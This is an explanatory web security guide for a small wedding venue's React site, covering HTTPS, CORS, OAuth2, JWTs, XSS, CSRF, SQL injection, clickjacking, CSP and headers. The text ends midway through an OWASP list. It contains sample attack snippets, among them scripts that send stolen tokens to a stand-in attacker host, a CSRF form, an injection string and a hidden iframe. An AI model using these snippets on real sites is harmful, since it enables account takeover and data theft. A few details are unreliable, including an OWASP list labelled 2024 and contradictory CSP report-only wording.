# Web Security Essentials for The Wool & Willow

## Introduction: Why This Matters for Your Project

The Wool & Willow is building a React single-page application (SPA) that will handle sensitive customer information: names, email addresses, phone numbers, event dates, preferences, and eventually payment information. Your venue couples trust you with their special day details. Web security isn't abstract compliance—it's about protecting that trust.

Your architecture involves several moving parts:
- **Your React SPA** hosted on `thewoolandwillow.com.au`
- **Auth0** for client portal authentication
- **Formspree** for contact form submissions
- **Potential future backend** for bookings and payments
- **Customer data** that must be protected from theft, modification, and unauthorized access

Without proper security, a single vulnerability could expose customer details, allow attackers to hijack accounts, or enable fraudulent bookings. This document explains the foundational security concepts you need to understand—not as a software engineer would, but as a business leader responsible for customer data.

---

## Core Concept 1: HTTPS and TLS—Trust Over the Wire

### The Problem: The Internet is Public

When your customer's browser connects to your website, data travels across multiple networks. Without protection, anyone between them and you (their ISP, network administrator, café WiFi operator) could see everything: emails, passwords, booking details, credit card numbers.

### How HTTPS Works: Encryption and Identity

HTTPS adds a security layer called **TLS (Transport Layer Security)**. It solves two problems:

1. **Encryption**: Data is scrambled so only your server and the customer's browser can read it
2. **Identity Verification**: The customer's browser confirms they're actually talking to *your* server, not a fake one

### The Certificate Chain of Trust

Your HTTPS setup relies on a chain of trust that works like a passport system:

```
┌─────────────────────────────────────────────────────────────┐
│ Customer's Browser                                          │
│ "Is this really The Wool & Willow?"                        │
└──────────────────────┬──────────────────────────────────────┘
                       │ Checks certificate against...
                       ▼
┌─────────────────────────────────────────────────────────────┐
│ Intermediate Certificate Authority (Let's Encrypt)          │
│ "I issued this cert, and I'm trusted by..."                │
└──────────────────────┬──────────────────────────────────────┘
                       │ Verifies signature from...
                       ▼
┌─────────────────────────────────────────────────────────────┐
│ Root Certificate Authority (e.g., ISRG Root X1)            │
│ Pre-installed in every browser as a trusted authority      │
└─────────────────────────────────────────────────────────────┘
```

**What this chain means:**
- Your server has a certificate signed by Let's Encrypt (an Intermediate CA)
- Let's Encrypt's certificate is signed by a Root CA (ISRG Root X1)
- Every browser includes the Root CA's public key by default
- When a browser visits your site, it uses that public key to verify the entire chain

If any link in this chain is broken, the browser shows a scary warning and blocks access. This is intentional—it protects customers.

### Your Setup: Azure's Auto-Provisioning

Azure simplifies this for you:

1. You configure your custom domain (`thewoolandwillow.com.au`) in Azure
2. Azure automatically provisions and renews Let's Encrypt certificates
3. HTTPS is enabled automatically
4. Certificates renew 30 days before expiry (you don't need to manage renewal dates)

**What to watch:**
- Domain verification must complete (Azure walks you through this)
- DNS records must point to Azure's infrastructure
- Let's Encrypt renews automatically—no action needed from you

### When Certificates Expire: The Customer Impact

If a certificate expires and isn't renewed (which shouldn't happen with Azure's automation):

```
Customer visits thewoolandwillow.com.au
↓
Browser requests HTTPS connection
↓
Server sends expired certificate
↓
Browser's date is after certificate's "valid until" date
↓
❌ "Your connection is not private" / "Certificate Expired" error
↓
Customer cannot access your site
```

**Real impact:** Customers can't make inquiries, couples can't access their portal, you lose bookings.

**Prevention:** Azure's automatic renewal handles this. Monitor your Azure dashboard occasionally to confirm certificate status shows "Active."

---

## Core Concept 2: Same-Origin Policy and CORS

### The Origin: What It Means

In web security, an "origin" is the combination of **protocol + domain + port**:

```
https://thewoolandwillow.com.au  → Protocol: https, Domain: thewoolandwillow.com.au, Port: 443 (default)
https://api.thewoolandwillow.com.au → Different origin (subdomain)
http://thewoolandwillow.com.au  → Different origin (protocol changed)
https://thewoolandwillow.com.au:8080 → Different origin (port changed)
```

Two URLs are the **same origin** only if all three parts match exactly.

### Why Browsers Block Cross-Origin Requests

Your React SPA is loaded from `https://thewoolandwillow.com.au`. By default, your JavaScript cannot make HTTP requests to a different origin (e.g., `https://formspree.io`). Here's why:

```
Malicious Attack Scenario:
─────────────────────────

1. Customer visits attacker's website (evil.com)
2. That site contains JavaScript that tries to:
   - Send an email through formspree.io (using customer's session)
   - Transfer booking information
   - Modify data in a different application

Without the Same-Origin Policy, JavaScript from evil.com
could manipulate any service the customer has logged into.
```

The **Same-Origin Policy** prevents this: JavaScript can only make requests to the same origin as the page it was loaded from. By default, JavaScript from `thewoolandwillow.com.au` cannot make requests to `formspree.io`.

### CORS: Controlled Cross-Origin Sharing

When you legitimately need cross-origin requests (like calling Formspree or Auth0), you use **CORS (Cross-Origin Resource Sharing)**. The remote server explicitly grants permission via HTTP headers:

```
Your React app (thewoolandwillow.com.au) sends request to Formspree
        │
        ▼
Formspree receives request
        │
        ▼ Formspree server checks: "Is thewoolandwillow.com.au allowed?"
        │
        ▼
If allowed, responds with header:
Access-Control-Allow-Origin: https://thewoolandwillow.com.au
        │
        ▼
Browser receives response header
        │
        ▼ Browser checks: "Yes, this origin is allowed to receive this response"
        │
        ▼
JavaScript in your app gets access to the response
```

**For The Wool & Willow's setup:**

- **Formspree**: Already configured to allow requests from your domain (you specify this in Formspree settings)
- **Auth0**: Already configured to allow your React app's domain in the Auth0 dashboard
- **Your backend** (if you add one later): You'll configure CORS headers to allow requests from `thewoolandwillow.com.au`

### Visualizing Allowed vs. Blocked Requests

```
Request Type                     From App              To Service          Status
────────────────────────────────────────────────────────────────────────────────
HTML Page Load                   Browser navigation    Same origin         ✅ Allowed
Internal API Call                React JavaScript      Same origin         ✅ Allowed
Formspree Contact Form           React JavaScript      Formspree API       ⚠️ CORS Required
Auth0 Login Redirect             Browser navigation    Auth0               ✅ Allowed
Auth0 Token Request              React JavaScript      Auth0 API           ⚠️ CORS Required
Tracking Pixel                   Image tag             Analytics server    ✅ Allowed*
(*Image requests don't require CORS by default)
```

---

## Core Concept 3: Authentication vs. Authorization

These terms are often confused but are fundamentally different:

### Authentication: "Are you who you claim to be?"

**Authentication** verifies identity. It answers: "Is this really the couple booking the venue?"

**Examples for The Wool & Willow:**
- Customer enters email and password → system confirms it matches records
- Customer uses their phone number with an OTP (one-time password)
- Couple logs in via Auth0 (outsourced identity verification)

**After authentication:** The system knows who the user is.

### Authorization: "Are you allowed to do this?"

**Authorization** grants permissions. It answers: "Is this verified person allowed to access their booking details?"

**Examples for The Wool & Willow:**

```
User: jane@example.com
├─ CAN view: Their own booking details
├─ CAN modify: Their own booking preferences
├─ CANNOT view: Other couple's bookings
└─ CANNOT access: Venue manager dashboard

User: manager@thewoolandwillow.com.au
├─ CAN view: All bookings
├─ CAN modify: Any booking details
├─ CAN access: Venue manager dashboard
└─ CAN generate: Reports
```

### The Wedding Venue Analogy

```
Scenario: Someone arrives at your venue
───────────────────────────────────────

🔓 Authentication (At the Door)
"Hi, who are you?"
"I'm Jane, I have a booking for June 15th"
→ Check ID, confirm booking exists
→ "Welcome! You're verified as our June 15th couple"

🔐 Authorization (Inside the Venue)
Jane wants to:
1. View her booking details (stored in office) → ✅ ALLOWED
2. View another couple's booking details → ❌ DENIED
3. Change the wedding date (in database) → ✅ ALLOWED
4. Change another couple's wedding date → ❌ DENIED
5. Access the staff break room → ❌ DENIED
```

---

## Core Concept 4: OAuth2 and OpenID Connect

### The Problem: Users Shouldn't Share Passwords

Traditionally, to access The Wool & Willow's portal, couples would:
1. Create an account with you
2. Give you their password
3. You store the password (hopefully hashed)

**Problems:**
- You're responsible for password security (a major liability)
- If your database is breached, customer passwords are exposed
- Customers reuse passwords across sites (if your site is breached, their email might work on their bank)
- You must handle password resets, account recovery, MFA

### The Solution: OAuth2 and OpenID Connect

Instead, you use **Auth0** (which implements OAuth2 and OpenID Connect). The flow:

```
1. Customer clicks "Login" on your site
2. Your React app redirects to Auth0's login page
3. Auth0 asks for email/password (or social login)
4. Customer authenticates with Auth0 (not you)
5. Auth0 redirects back to your site with a token
6. Your React app uses that token to access the customer's data
```

**Result:** You never see the customer's password. Auth0 handles all the security.

### The OAuth2 Authorization Code Flow: Step by Step

This is the most common and secure OAuth2 flow. Here's how it works with Auth0 for The Wool & Willow:

```
┌─────────────────────┐
│   Customer's        │
│   Browser/Device    │
└──────────┬──────────┘
           │
           │ 1. Customer clicks "Login with Auth0"
           │
           ▼
┌──────────────────────────────────────────────┐
│ Your React App (thewoolandwillow.com.au)     │
│ Redirects to Auth0                           │
└────────┬─────────────────────────────────────┘
         │
         │ 2. Browser navigates to:
         │ https://your-auth0-domain.auth0.com/authorize?
         │   client_id=YOUR_APP_ID
         │   redirect_uri=https://thewoolandwillow.com.au/callback
         │   scope=openid profile email
         │   response_type=code
         │
         ▼
┌──────────────────────────────────────────────┐
│ Auth0 Login Page                             │
│ (Customer enters email/password or           │
│  social login like Google)                   │
└────────┬─────────────────────────────────────┘
         │
         │ 3. Auth0 verifies credentials
         │
         │ 4. Auth0 generates an authorization code
         │    (a temporary, single-use token)
         │
         │ 5. Auth0 redirects back to:
         │ https://thewoolandwillow.com.au/callback?
         │   code=AUTH_CODE
         │   state=random_value
         │
         ▼
┌──────────────────────────────────────────────┐
│ Your React App Callback Page                 │
│ (Backend or React function)                  │
│                                              │
│ Receives authorization code                  │
└────────┬─────────────────────────────────────┘
         │
         │ 6. Your app's backend exchanges code for token
         │    (This happens server-to-server, not in browser)
         │    POST to Auth0: code + client_secret
         │
         ▼
┌──────────────────────────────────────────────┐
│ Auth0 Token Endpoint                         │
│                                              │
│ Verifies code is legitimate and unused       │
│ Generates tokens:                            │
│ - ID Token (identity info)                   │
│ - Access Token (permission to access APIs)   │
│ - Refresh Token (optional, for later)        │
└────────┬─────────────────────────────────────┘
         │
         │ 7. Tokens returned to your app's backend
         │
         ▼
┌──────────────────────────────────────────────┐
│ Your React App                               │
│                                              │
│ Backend stores tokens securely               │
│ (httpOnly cookie or secure session)          │
│                                              │
│ Redirects customer to portal                 │
└────────┬─────────────────────────────────────┘
         │
         │ 8. React app uses access token to call APIs
         │    Authorization: Bearer ACCESS_TOKEN
         │
         ▼
┌──────────────────────────────────────────────┐
│ Your Backend / Database                      │
│                                              │
│ Validates token is authentic (via Auth0)     │
│ Returns customer's booking data              │
└──────────────────────────────────────────────┘
```

**Why this flow is secure:**

1. **Authorization code is single-use**: Even if intercepted, it can't be used twice
2. **Backend uses client secret**: The code-to-token exchange happens server-to-server with a secret (never exposed to browser)
3. **Tokens are short-lived**: Access tokens expire in minutes/hours, limiting damage if stolen
4. **User never shares password with you**: Auth0 handles credential security

### What Auth0 Provides for The Wool & Willow

```
Without Auth0              With Auth0
────────────────────────────────────────────
You manage passwords       Auth0 manages passwords
You handle MFA setup       Auth0 provides MFA options
You encrypt passwords      Auth0 handles encryption
You manage resets          Auth0 handles resets
You handle breaches        Auth0 handles compliance
Security liability on you   Security delegated to specialist
```

---

## Core Concept 5: JSON Web Tokens (JWTs)

### What Is a JWT?

A **JWT (JSON Web Token)** is a compact, self-contained way to transmit information between systems. It's commonly used in OAuth2 flows and for authentication in SPAs.

### The Structure: Header.Payload.Signature

A JWT looks like this string:

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.
eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkphbmUgU21pdGgiLCJpYXQiOjE1MTYyMzkwMjJ9.
TJVA95OrM7E2cBab30RMHrHDcEfxjoYZgeFONFh7HgQ
```

This is three parts separated by dots, each base64-encoded:

**Part 1: Header**
```json
{
  "alg": "HS256",      // Signing algorithm
  "typ": "JWT"         // Token type
}
```

**Part 2: Payload (Claims)**
```json
{
  "sub": "1234567890",           // Subject (who is this token for?)
  "name": "Jane Smith",           // User's name
  "iat": 1516239022,             // Issued at (timestamp)
  "exp": 1516242622,             // Expires at (timestamp)
  "email": "jane@example.com",    // User's email
  "booking_id": "BK-2024-001"     // Custom claim
}
```

**Part 3: Signature**
```
HMACSHA256(
  base64UrlEncode(header) + "." +
  base64UrlEncode(payload),
  secret_key
)
```

The signature is created by hashing the header and payload with a secret key. This ensures:
- The token hasn't been tampered with (if payload changes, signature becomes invalid)
- The token was issued by the authority that signed it

### How JWTs Work in Your SPA

```
1. User logs in via Auth0
   │
   ▼
2. Auth0 generates JWT:
   {
     "sub": "jane@example.com",
     "name": "Jane Smith",
     "exp": 1709554800,  // Expires in 1 hour
     "aud": "your-app-id"
   }
   │
   ▼
3. React app stores JWT (in httpOnly cookie or localStorage)
   │
   ▼
4. React makes API request with JWT:
   GET /api/booking
   Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
   │
   ▼
5. Backend receives request
   │
   ▼
6. Backend extracts JWT from Authorization header
   │
   ▼
7. Backend verifies signature using Auth0's public key
   (If signature is invalid, token was forged or tampered with)
   │
   ▼
8. Backend checks expiration time
   (If expired, user must re-login)
   │
   ▼
9. Backend reads claims (user ID, email, custom data)
   │
   ▼
10. Backend knows who made the request → returns their data
```

### Access Tokens vs. Refresh Tokens

**Access Token**
- Short-lived (15 minutes to 1 hour)
- Used to access protected APIs
- If stolen, damage is limited to the token's lifetime
- Example: `Authorization: Bearer ACCESS_TOKEN`

**Refresh Token**
- Long-lived (days or weeks)
- Never sent to APIs
- Only used to request new access tokens
- Stored securely (httpOnly cookie)
- If stolen, attacker can get new access tokens indefinitely

**The Pattern:**
```
1. User logs in
   Auth0 returns: access_token (1 hour) + refresh_token (30 days)

2. React app uses access_token for API calls
   GET /api/booking
   Authorization: Bearer ACCESS_TOKEN

3. After 1 hour, access_token expires
   API returns 401 Unauthorized

4. React app uses refresh_token to get new access_token
   POST /auth/refresh
   { refresh_token: REFRESH_TOKEN }

5. Auth0 validates refresh_token, returns new access_token
   (Refresh token not rotated in this scenario, but some systems do)

6. React app retries original request with new access_token
   ✅ Request succeeds
```

**For The Wool & Willow:**
- Auth0 handles token generation and rotation
- Your React app receives tokens from Auth0
- Your backend validates tokens are authentic
- You never create JWTs yourself (Auth0 does)

---

## Core Concept 6: Session Management and Token Storage

### The Core Question: Where Do You Store Tokens?

After login, your app has a JWT access token. Where should it be stored?

### Option 1: localStorage (Browser Storage)

```javascript
// Storing in localStorage
localStorage.setItem('access_token', jwtToken);

// Retrieving for API calls
const token = localStorage.getItem('access_token');
fetch('/api/booking', {
  headers: { 'Authorization': `Bearer ${token}` }
});
```

**Advantages:**
- Easy to implement
- Survives page refreshes
- Available across browser tabs

**Dangers:**
```
Vulnerability: XSS (Cross-Site Scripting)
──────────────────────────────────────────

Attacker injects malicious JavaScript into your page:
<script>
  const token = localStorage.getItem('access_token');
  fetch('https://attacker.com?token=' + token);
</script>

Result: Token is sent to attacker's server
Impact: Attacker can impersonate the user
```

**Verdict:** localStorage should NOT be used for sensitive tokens.

### Option 2: httpOnly Cookies

```javascript
// Backend sets cookie (not accessible to JavaScript)
// Response header:
Set-Cookie: access_token=eyJhbGc...; HttpOnly; Secure; SameSite=Strict

// JavaScript CANNOT read the cookie
console.log(document.cookie); // Won't include access_token

// But browser automatically includes cookie in requests
fetch('/api/booking', {
  credentials: 'include'
  // Cookie is automatically sent by browser
});
```

**Advantages:**
- Invisible to JavaScript (immune to XSS attacks)
- Automatically included in requests
- Browser enforces SameSite policy (prevents CSRF)

**Disadvantages:**
- Requires backend to set cookie (can't do in pure frontend)
- More complex to manage (especially with CORS)

**Verdict:** httpOnly cookies are the gold standard for token storage in SPAs.

### Option 3: In-Memory Storage

```javascript
let accessToken = null;

// After login
accessToken = response.access_token;

// On page refresh
accessToken = null; // Token is lost
```

**Advantages:**
- Immune to XSS (not persisted)
- Immune to CSRF (not in cookies)

**Disadvantages:**
- Token lost on page refresh (bad UX)
- Not available across tabs
- Requires refresh token to restore on reload

**Verdict:** In-memory + refresh token is good for security, but requires careful implementation.

### Recommendation for The Wool & Willow

```
┌─────────────────────────────────────────────────────────┐
│ Recommended Architecture                                │
├─────────────────────────────────────────────────────────┤
│                                                         │
│ 1. Backend receives OAuth code from Auth0              │
│ 2. Backend exchanges code for tokens with Auth0        │
│ 3. Backend stores tokens securely:                     │
│    - Access token in httpOnly, Secure cookie           │
│    - Refresh token in httpOnly, Secure cookie          │
│ 4. Frontend never sees raw tokens                      │
│ 5. Frontend makes API calls to backend                 │
│    - Browser auto-includes cookie                      │
│    - Backend validates token, returns data             │
│ 6. Backend handles token refresh transparently         │
│                                                         │
│ Result: Frontend is simple, tokens are secure          │
│         XSS attacks can't steal tokens                 │
│         CSRF protection is automatic                   │
└─────────────────────────────────────────────────────────┘
```

---

## Core Concept 7: Common Web Vulnerabilities

### Vulnerability 1: Cross-Site Scripting (XSS)

**What is XSS?**

Attackers inject malicious JavaScript into your website. When customers visit, that JavaScript runs in their browser and can:
- Steal cookies or tokens
- Redirect users to phishing sites
- Capture form input (e.g., payment data)
- Modify page content (fake login forms)

**Example Attack:**

```
Attacker compromises a booking form field and injects:
<script>
fetch('https://attacker.com/steal', {
  body: JSON.stringify({
    token: localStorage.getItem('access_token'),
    email: getUserEmail()
  })
});
</script>

When customers visit your contact form, this script runs
and sends their token to the attacker.
```

**How React Protects You:**

React's JSX automatically escapes all values:

```jsx
// Safe - React escapes the string
const name = "<img src=x onerror='alert(1)'>";
return <div>Welcome, {name}!</div>;

// Rendered as:
// <div>Welcome, &lt;img src=x onerror='alert(1)'&gt;!</div>
// The HTML tags are escaped, so they don't execute
```

**The Danger: dangerouslySetInnerHTML**

React has a function that disables this protection:

```jsx
// DANGEROUS - DO NOT DO THIS
const formData = getUserInput(); // User enters: <img src=x onerror='alert(1)'>
return <div dangerouslySetInnerHTML={{__html: formData}} />;

// The JavaScript WILL execute
// This is a security hole
```

**Rule:** Never use `dangerouslySetInnerHTML` with user input. If you must render HTML, sanitize it first with a library like `DOMPurify`.

**Prevention Checklist:**
```
✅ Use React's built-in escaping (default behavior)
✅ Never use dangerouslySetInnerHTML
✅ If you must render HTML, use DOMPurify
✅ Keep dependencies updated (libraries with XSS fixes)
✅ Set Content Security Policy headers (see below)
✅ Use httpOnly cookies for tokens (not localStorage)
```

### Vulnerability 2: Cross-Site Request Forgery (CSRF)

**What is CSRF?**

Attackers trick customers into making unwanted requests to your site. They don't get the response—they just need the browser to send the request.

**Example Attack:**

```
1. Customer is logged into their Wool & Willow portal
   (Access token in httpOnly cookie)

2. Customer visits attacker's website
   (E.g., a link in an email: "Check out this venue inspiration!")

3. Attacker's site contains hidden code:
   <img src="https://thewoolandwillow.com.au/api/booking/1/delete" />

   or

   <form action="https://thewoolandwillow.com.au/api/booking/1/cancel">
     <input type="hidden" name="reason" value="Cancelled by attacker">
   </form>
   <script>document.forms[0].submit();</script>

4. Browser sends the request to your API
   (With the customer's httpOnly cookie automatically included)

5. Your API sees a valid token and processes the request
   ❌ Booking is deleted without the customer's knowledge
```

**Why Your SPA Is Partially Protected:**

Modern SPAs with token-based auth are less vulnerable to CSRF because:

```
Traditional Form-based Request:
─────────────────────────────
<form action="/api/booking/delete" method="POST">
  ✅ Attacker can make this request
  ✅ httpOnly cookie is auto-included
  ✅ CSRF attack works

Token-based Request (Your SPA):
───────────────────────────────
fetch('/api/booking/delete', {
  method: 'POST',
  headers: {
    'Authorization': 'Bearer TOKEN'
  }
})

Attacker can't execute this from their site because:
❌ JavaScript runs in attacker's domain
❌ Can't access your site's localStorage/cookies
❌ Can't set Authorization header on cross-origin request
✅ CORS blocks the request
```

**But You Still Need Protection: SameSite Cookies**

If tokens are in httpOnly cookies, set SameSite:

```
Set-Cookie: access_token=...; HttpOnly; Secure; SameSite=Strict
```

**SameSite Values:**

```
SameSite=Strict
├─ Cookie only included on requests from thewoolandwillow.com.au
├─ Requests from attacker's site DON'T include the cookie
└─ Most secure, but breaks some legitimate use cases

SameSite=Lax (Recommended)
├─ Cookie included on:
│  ├─ Same-site navigation (following a link TO your site)
│  └─ Requests TO your site from your site
├─ Cookie NOT included on:
│  ├─ Cross-site form submissions
│  └─ Cross-site image requests
└─ Balances security and usability

SameSite=None
├─ Cookie included on all requests (same-site and cross-site)
├─ Requires Secure flag (HTTPS only)
└─ Use only when necessary (e.g., embedded iframes)
```

**Prevention Checklist:**
```
✅ Use SameSite cookies (Lax or Strict)
✅ Use token-based auth (not session cookies)
✅ Validate that requests come from expected origins
✅ Use POST/PUT/DELETE for state-changing operations
  (GET should never modify data)
✅ Avoid exposing sensitive operations via GET
✅ Add CSRF token to forms if using form-based auth
```

### Vulnerability 3: Injection Attacks (SQL Injection)

**What is SQL Injection?**

Attackers insert SQL commands into user input. If your app constructs SQL queries by concatenating strings, attackers can break out of the intended query and run arbitrary commands.

**Example (If You Build a Backend Later):**

```
// VULNERABLE CODE - DO NOT USE
function getBooking(bookingId) {
  const query = "SELECT * FROM bookings WHERE id = '" + bookingId + "'";
  return database.run(query);
}

// If bookingId = "1' OR '1'='1"
// Query becomes: SELECT * FROM bookings WHERE id = '1' OR '1'='1'
// Result: Returns ALL bookings, including other couples' data
```

**Safe Approach: Parameterized Queries**

```
// SAFE CODE - USE THIS
function getBooking(bookingId) {
  const query = "SELECT * FROM bookings WHERE id = ?";
  return database.run(query, [bookingId]);
  // Database driver handles escaping, injection is impossible
}
```

**Prevention Checklist:**
```
✅ NEVER concatenate user input into SQL queries
✅ Always use parameterized queries / prepared statements
✅ Use ORMs (Object-Relational Mapping) like Prisma or TypeORM
  (They handle this automatically)
✅ Validate and sanitize input (defense in depth)
✅ Use least privilege: Database users should have minimal permissions
✅ Keep database software updated
```

### Vulnerability 4: Clickjacking

**What is Clickjacking?**

Attackers embed your site in an invisible iframe and trick customers into clicking on it without knowing. For example:

```
Attacker creates page with:
<iframe src="https://thewoolandwillow.com.au/portal"
        style="opacity: 0.0; width: 500px; height: 500px;"></iframe>

Visible content: "Click here to claim your prize!"

When customer clicks on the "prize" button, they're actually
clicking a button inside your portal iframe (invisible).

Result: Unwanted action in your portal
(E.g., changing booking date, deleting account)
```

**Prevention: HTTP Security Headers**

Set these headers in your server response:

```
X-Frame-Options: DENY
├─ Your site cannot be embedded in iframes
├─ Even by your own domain
└─ Most restrictive, but safest

X-Frame-Options: SAMEORIGIN
├─ Your site can be embedded by same-origin pages
├─ Prevents attacker's site from embedding you
└─ Use this if you embed yourself in iframes

X-Frame-Options: ALLOW-FROM https://trusted-partner.com
├─ Allow framing from specific domain
├─ Older browsers may not support this
└─ Use Content-Security-Policy frame-ancestors instead
```

Or use Content Security Policy (explained below):

```
Content-Security-Policy: frame-ancestors 'none'
├─ Modern equivalent to X-Frame-Options: DENY
└─ Blocks all framing
```

**Prevention Checklist:**
```
✅ Set X-Frame-Options: DENY or SAMEORIGIN
✅ Set Content-Security-Policy: frame-ancestors
✅ Use window.self check in JavaScript (defense in depth)
  if (window.self !== window.top) {
    // Page is in an iframe, navigate to top
    window.top.location = window.self.location;
  }
```

---

## Core Concept 8: Content Security Policy (CSP)

### What CSP Does

**Content Security Policy** is an HTTP header that tells the browser what content is allowed to load and execute on your page. It prevents multiple attack types at once:

- XSS attacks (blocks inline scripts and unauthorized external scripts)
- Clickjacking (blocks framing)
- Form submissions to malicious sites
- Malicious redirects

### How CSP Works

The browser receives this header:

```
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'unsafe-inline';
  style-src 'self' fonts.googleapis.com
```

The browser then enforces these rules:
- Scripts can only load from your own domain (`'self'`) or specific domains
- Images can come from anywhere (`default-src` applies)
- Styles can come from your domain or Google Fonts
- Anything not explicitly allowed is blocked

### Example CSP for The Wool & Willow

```
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'unsafe-inline' auth0.auth0.com cdn.auth0.com;
  style-src 'self' 'unsafe-inline' fonts.googleapis.com;
  font-src 'self' fonts.gstatic.com;
  connect-src 'self' api.formspree.io api.auth0.com;
  img-src 'self' data: https:;
  frame-src auth0.auth0.com;
  form-action 'self' api.formspree.io;
  frame-ancestors 'none'
```

**Breaking this down:**

```
default-src 'self'
├─ By default, only allow content from your domain
└─ Applies to: images, fonts, XMLHttpRequest, etc.

script-src 'self' 'unsafe-inline' auth0.auth0.com cdn.auth0.com
├─ Allow scripts from: your domain, Auth0, and inline scripts
├─ 'unsafe-inline' allows <script> tags in HTML
│  (Consider removing after initial setup, but React apps often need it)
└─ Auth0 scripts must be explicitly allowed

style-src 'self' 'unsafe-inline' fonts.googleapis.com
├─ Allow CSS from: your domain, inline styles, Google Fonts
├─ 'unsafe-inline' allows <style> tags in HTML
│  (Necessary for React apps with CSS-in-JS)
└─ Most React component libraries use this

connect-src 'self' api.formspree.io api.auth0.com
├─ Allow fetch/XMLHttpRequest to: your domain, Formspree, Auth0
├─ This is where your API calls are allowed
└─ Any other API will be blocked

img-src 'self' data: https:
├─ Allow images from: your domain, data URLs, any HTTPS site
└─ Useful for user-uploaded photos, external images

frame-src auth0.auth0.com
├─ Allow iframes from: Auth0 login pages
└─ Blocks attacker iframes

form-action 'self' api.formspree.io
├─ Allow form submissions to: your domain, Formspree
└─ Prevents forms submitting to malicious sites

frame-ancestors 'none'
├─ Don't allow your site to be embedded in iframes
└─ Clickjacking protection
```

### Testing CSP

When you first deploy CSP, use `Content-Security-Policy-Report-Only` header:

```
Content-Security-Policy-Report-Only: ...
```

This tells the browser to:
- Enforce the policy
- But also send violation reports to your monitoring endpoint
- Not actually block content

Use this during testing to find resources that violate the policy without breaking your site. Once you've fixed violations, switch to the actual `Content-Security-Policy` header.

---

## Core Concept 9: Security Headers Checklist

Beyond HTTPS, CORS, and CSP, set these HTTP response headers:

### Essential Headers

```
Header                              Value                   Purpose
──────────────────────────────────────────────────────────────────────────────
Strict-Transport-Security           max-age=31536000;       Force HTTPS, prevent
                                    includeSubDomains       downgrade attacks

X-Content-Type-Options              nosniff                 Prevent MIME-type sniffing
                                                            (attackers can't trick
                                                            browser into executing
                                                            files as scripts)

X-Frame-Options                     DENY                    Prevent clickjacking
                                    or SAMEORIGIN

X-XSS-Protection                    1; mode=block           Legacy XSS protection
                                                            (for older browsers)

Referrer-Policy                     strict-origin-         Control what referrer
                                    when-cross-origin       info is sent to other
                                                            sites. Prevents leaking
                                                            sensitive URLs

Permissions-Policy                  accelerometer=(),       Control which browser
                                    camera=(),              features scripts can
                                    microphone=()           access (microphone,
                                                            camera, geolocation)
```

### Example Security Header Set for The Wool & Willow

```
# Azure App Service / Backend Configuration

Strict-Transport-Security: max-age=31536000; includeSubDomains
├─ Force HTTPS for 1 year
├─ Apply to all subdomains
└─ Prevent SSL downgrade attacks

X-Content-Type-Options: nosniff
├─ Disable MIME sniffing
├─ Browser respects Content-Type header
└─ Prevent .txt files being executed as scripts

X-Frame-Options: DENY
├─ Block all framing
├─ Clickjacking prevention
└─ You don't need to embed in iframes

Content-Security-Policy: default-src 'self'; script-src 'self' auth0.auth0.com; style-src 'self' 'unsafe-inline'; connect-src 'self' api.auth0.com api.formspree.io; frame-ancestors 'none'
├─ Comprehensive XSS protection
├─ Control which resources load
└─ See CSP section above

Referrer-Policy: strict-origin-when-cross-origin
├─ Send referrer only for same-origin
├─ For cross-origin, send only the domain (not path with potential sensitive info)
└─ Balance between privacy and functionality

Permissions-Policy: geolocation=(), microphone=(), camera=(), payment=()
├─ Disable unnecessary browser capabilities
├─ Your site doesn't need these permissions
└─ Reduce attack surface
```

### Setting Headers in Azure

If your backend is in Azure App Service:

**Option 1: web.config (ASP.NET)**
```xml
<system.webServer>
  <httpProtocol>
    <customHeaders>
      <add name="Strict-Transport-Security" value="max-age=31536000; includeSubDomains" />
      <add name="X-Content-Type-Options" value="nosniff" />
      <add name="X-Frame-Options" value="DENY" />
      <add name="Content-Security-Policy" value="default-src 'self'; script-src 'self' auth0.auth0.com" />
    </customHeaders>
  </httpProtocol>
</system.webServer>
```

**Option 2: Node.js / Express**
```javascript
const express = require('express');
const app = express();

app.use((req, res, next) => {
  res.setHeader('Strict-Transport-Security', 'max-age=31536000; includeSubDomains');
  res.setHeader('X-Content-Type-Options', 'nosniff');
  res.setHeader('X-Frame-Options', 'DENY');
  res.setHeader('Content-Security-Policy', "default-src 'self'");
  next();
});
```

**Option 3: Azure Application Gateway**
- Configure WAF rules to add headers
- Or use Azure Front Door with header manipulation

---

## Core Concept 10: OWASP Top 10 Overview

The **OWASP Top 10** is a list of the most critical web application security risks, updated every 3-4 years. Here's the 2024 ranking and which apply to your stack:

```
Rank  Risk                                Relevance to You  Priority
────────────────────────────────────────────────────────────────────
 1.   Broken Access Control              HIGH              🔴 Critical
      ├─ Users can access data they       (Couples seeing
      │  shouldn't (other bookings)       other bookings)
      ├─ Privilege escalation
      │  (Customer becoming admin)
      └─ Solution: Validate authorization in Auth0 and backend

 2.   Cryptographic Failures              MEDIUM           🟠 Important
      ├─ Unencrypted data in transit      (HTTPS, TLS
      │  (old HTTP connections)           handles this)
      ├─ Weak encryption algorithms
      └─ Solution: HTTPS only, strong TLS

 3.   Injection                           MEDIUM           🟠 Important
      ├─ SQL injection (if you build      (If you add
      │  a backend)                       a backend)
      ├─ Command injection
      └─ Solution: Parameterized queries

 4.   Insecure Design                     HIGH              🔴 Critical
      ├─ Authentication designed poorly
      │  (e.g., storing passwords in DB)
      ├─ Flawed security requirements
      └─ Solution: Use Auth0, follow OAuth2

 5.   Security Misconfiguration           HIGH              🔴 Critical
      ├─ Default credentials left active
      ├─ CORS configured too permissively
      ├─ Debug mode enabled in production
      └─ Solution: Azure security defaults, this doc

 6.   Vulnerable and Outdated             MEDIUM           🟠 Important
      Components                          (npm dependencies)
      ├─ Outdated npm packages
      ├─ Unpatched libraries
      └─ Solution: npm audit, Dependabot

 7.   Authentication Failures             MEDIUM-HIGH      🟠 Important
      ├─ Weak password policies
      ├─ Brute force attacks
      ├─ Session fixation
      └─ Solution: Auth0 provides strong auth

 8.   Software and Data Integrity         MEDIUM           🟠 Important
      Failures                            (Dependent on
      ├─ Malicious npm packages          your supply chain)
      ├─ Untrusted CI/CD
      └─ Solution: Verify package sources

 9.   Logging and Monitoring              MEDIUM           🟠 Important
      Failures                            (Set up monitoring)
      ├─ No security logs
      ├─ No intrusion detection
      └─ Solution: Azure Monitor, Auth0 logs

